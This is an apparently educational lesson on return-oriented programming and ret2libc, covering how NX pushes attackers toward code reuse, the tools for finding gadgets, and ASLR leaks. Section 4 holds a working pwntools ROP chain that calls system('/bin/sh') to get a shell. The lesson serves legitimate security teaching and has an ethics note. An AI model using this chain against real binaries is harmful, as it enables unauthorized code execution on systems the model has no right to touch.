---
title: ROP and ret2libc
status: draft
level: advanced
time: 150 min
created: 2026-12-20
prerequisites: [05-reverse-engineering/lessons/04-protections-and-mitigations]
tools: [gdb, pwndbg, pwntools, ROPgadget, ropper, checksec]
lab-safe: yes
---

# Module D.05 — ROP and ret2libc

> After this lesson you can explain why NX forces code-reuse, build a small ROP chain, and perform a ret2libc attack to call `system("/bin/sh")` using code already in the binary/libc — in your lab.

## 1. Concept

**NX** (D.04) makes the stack non-executable, so you can no longer inject and run shellcode. The answer is **code reuse**: instead of supplying new code, you chain together snippets of *existing* code.

- **ROP (Return-Oriented Programming):** find short instruction sequences ending in `ret` — **gadgets** (e.g. `pop rdi; ret`) — and chain them by placing their addresses on the stack. Each `ret` jumps to the next gadget, letting you set up registers and make calls.
- **ret2libc:** a special case — instead of your own logic, you set up the arguments and `ret` straight into a libc function like `system()`, with `"/bin/sh"` as its argument.

Analogy: NX bans you from bringing your own tools, so you build what you need out of tools already lying around the workshop — picking up one piece at a time (`pop rdi` loads an argument), then operating the machine that's already there (`system`).

New terms (→ `01-docs/GLOSSARY.md`): **gadget**, **ROP chain**, **ret2libc**, **`pop rdi; ret`**, **PLT/GOT**, **libc base / leak**.

## 2. Why it matters

- **Defender's view:** explains why NX alone isn't enough and why ASLR (randomising libc) + full RELRO + CFI are needed together. A ROP chain is the reason "non-executable stack" didn't end exploitation.
- **Attacker's view:** the standard technique once NX is on — and the stepping stone to modern exploitation. OSCP-adjacent and core to CTF pwn.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `checksec --file=BIN` | Confirm NX on (and whether PIE/ASLR complicate it) |
| `ROPgadget --binary BIN` | List ROP gadgets |
| `ROPgadget --binary BIN --only "pop\|ret"` | Just the useful pops |
| `ropper -f BIN --search "pop rdi"` | Alternative gadget finder |
| `objdump -d BIN \| grep system` / `p system` (gdb) | Find `system`'s address |
| `strings -a -t x BIN \| grep /bin/sh` | Find a `"/bin/sh"` string |
| pwntools `ROP(elf)` | Build chains programmatically |

## 4. Demonstration

Full worked attack lives in [`../../14-documentation/writeups/02-ret2libc-ctf.md`](../../14-documentation/writeups/02-ret2libc-ctf.md) (a 32-bit, NX-on target). The 64-bit shape of a ret2libc, once you have the offset (from D.03) and the needed addresses:

```python
#!/usr/bin/env python3
# ret2libc skeleton (lab only) — call system("/bin/sh")
from pwn import *

elf  = ELF("./target")
libc = elf.libc                       # or the provided libc

OFFSET   = 72
pop_rdi  = 0x0000000000401293         # from ROPgadget --only "pop|ret"
binsh    = next(libc.search(b"/bin/sh"))
system   = libc.sym["system"]
ret      = 0x000000000040101a         # a bare `ret` for stack alignment

payload  = b"A"*OFFSET
payload += p64(ret)                   # align the stack (movaps safety)
payload += p64(pop_rdi)               # gadget: pop next value into rdi
payload += p64(binsh)                 # rdi = pointer to "/bin/sh"
payload += p64(system)                # call system(rdi)

io = process("./target")
io.sendline(payload)
io.interactive()                      # => shell
```

What to notice:

- `pop rdi; ret` loads the **first argument** (`rdi`) per the calling convention (D.01), then `ret` continues the chain.
- The extra bare `ret` fixes a 16-byte **stack alignment** requirement that crashes `system` on modern glibc (`movaps`) if skipped — a classic gotcha.
- **ASLR + PIE** randomise libc's base, so a real ret2libc usually needs an **info leak** first (print a GOT entry via a `puts`/`printf` the program already calls) to compute `system`'s real address. Non-PIE/ASLR-off lab binaries let you hardcode addresses while you learn the mechanics.

## 5. Hands-on practice

Target: *a lab binary built with NX on (rebuild `samples/with_nx` or the ret2libc writeup's target).*

1. `checksec` — confirm NX enabled.
2. Find `pop rdi; ret` and a bare `ret` with ROPgadget.
3. Locate `system` and a `"/bin/sh"` string (or via libc).
4. Build the chain with the D.03 offset; include the alignment `ret`.
5. Land a shell. Then (stretch) enable ASLR and add a `puts`-based libc leak.

## 6. Verification

- [ ] I confirmed NX forces code reuse (no shellcode).
- [ ] I found and used a `pop rdi; ret` gadget.
- [ ] I called `system("/bin/sh")` via ret2libc.
- [ ] I can explain why an alignment `ret` was needed.

## 7. Check yourself

1. Why does NX make shellcode injection fail, and what replaces it?
2. What is a ROP gadget, and why must it end in `ret`?
3. In a 64-bit ret2libc, how do you get `"/bin/sh"` into the first argument?
4. Why does ASLR usually force you to leak an address first?

(Answers at the bottom.)

## 8. Ethics and safety note

ROP/ret2libc are real exploitation. Only against binaries you compiled or CTF samples you're permitted to study. Never target software you don't own. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save gadgets, the chain, and output to `exploits/rop/`; full writeup in `14-documentation/writeups/02-ret2libc-ctf.md`. Commit:

```bash
git add -A && git commit -m "rev-eng: add D.05 (ROP and ret2libc)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `system` crashes immediately | Stack misalignment | Prepend a bare `ret` gadget before the chain |
| Wrong libc addresses | ASLR/PIE on, or wrong libc | Leak at runtime; identify libc (libc-database) |
| No `pop rdi; ret` | Small binary | Use libc gadgets, or `__libc_csu_init` universal gadget |
| 32-bit vs 64-bit confusion | Args on stack (32-bit) not registers | 32-bit passes args on the stack after the return addr |

## Further reading

- Writeup 02 (full ret2libc); "ROP Emporium" (practice); pwntools ROP docs; next: D.06.

## Answers

1. NX makes the stack non-executable so injected code won't run; you reuse existing executable code via ROP/ret2libc.
2. A short existing instruction sequence ending in `ret`; the `ret` chains to the next gadget's address on the stack.
3. Use a `pop rdi; ret` gadget to load the address of `"/bin/sh"` into `rdi` (the first-argument register), then `ret` into `system`.
4. ASLR randomises libc's base each run, so addresses aren't known ahead of time; you leak one at runtime to compute the rest.
